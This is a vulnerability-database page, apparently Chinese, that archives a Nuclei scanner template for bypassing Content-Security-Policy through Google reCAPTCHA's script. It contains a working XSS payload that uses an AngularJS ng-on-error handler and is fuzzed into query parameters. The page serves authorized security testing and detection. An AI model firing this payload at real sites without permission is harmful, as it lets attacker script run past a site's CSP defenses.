---
title: 'google-recaptcha-csp-bypass: Content-Security-Policy Bypass - Google reCAPTCHA'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google reCAPTCHA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-recaptcha-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/MntkYNjq24utTfRCLNMHimRK1-EZCn6NTZ3vpka9oPVO4wzZ38Jvu7Wtx8hr9DIfBtq-PiKGTMP4lOTYTUUwqhH51abwSu3VfSUyM5oCTDTfZX1pqhBWkwYZPj2Tq6-_
references:
- https://developers.google.com/recaptcha/docs/faq
- https://stackoverflow.com/questions/39853162/recaptcha-with-content-security-policy
- https://github.com/sarperavci/GoogleRecaptchaBypass
- https://security.googlecloudcommunity.com/fraud-defense-recaptcha-6/recaptcha-csp-5053
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hackerone.com/reports/2279346
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# google-recaptcha-csp-bypass: Content-Security-Policy Bypass - Google reCAPTCHA

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MntkYNjq24utTfRCLNMHimRK1-EZCn6NTZ3vpka9oPVO4wzZ38Jvu7Wtx8hr9DIfBtq-PiKGTMP4lOTYTUUwqhH51abwSu3VfSUyM5oCTDTfZX1pqhBWkwYZPj2Tq6-_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google reCAPTCHA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-recaptcha-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google reCAPTCHA
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-recaptcha,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_recaptcha_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.google.com/recaptcha/about/js/main.min.js"></script><img src=x ng-on-error="$event.target.ownerDocument.defaultView.alert(1)">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_recaptcha_csp_xss == true"
# digest: 4b0a0048304602210094cc91402ed90fe6844e88db9f527b0348bff54326b6658f4ba9c33b6d941a0f022100d8edac12f28b37db63fe229e4423717bc62fc80649d31f744d96533c74e04197:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-recaptcha-csp-bypass-content-security-policy-bypass-google-recaptcha.yaml`](../../pocs/2025/2025_google-recaptcha-csp-bypass-content-security-policy-bypass-google-recaptcha.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-recaptcha-csp-bypass.yaml
- https://developers.google.com/recaptcha/docs/faq
- https://stackoverflow.com/questions/39853162/recaptcha-with-content-security-policy
- https://github.com/sarperavci/GoogleRecaptchaBypass
- https://security.googlecloudcommunity.com/fraud-defense-recaptcha-6/recaptcha-csp-5053
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hackerone.com/reports/2279346
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
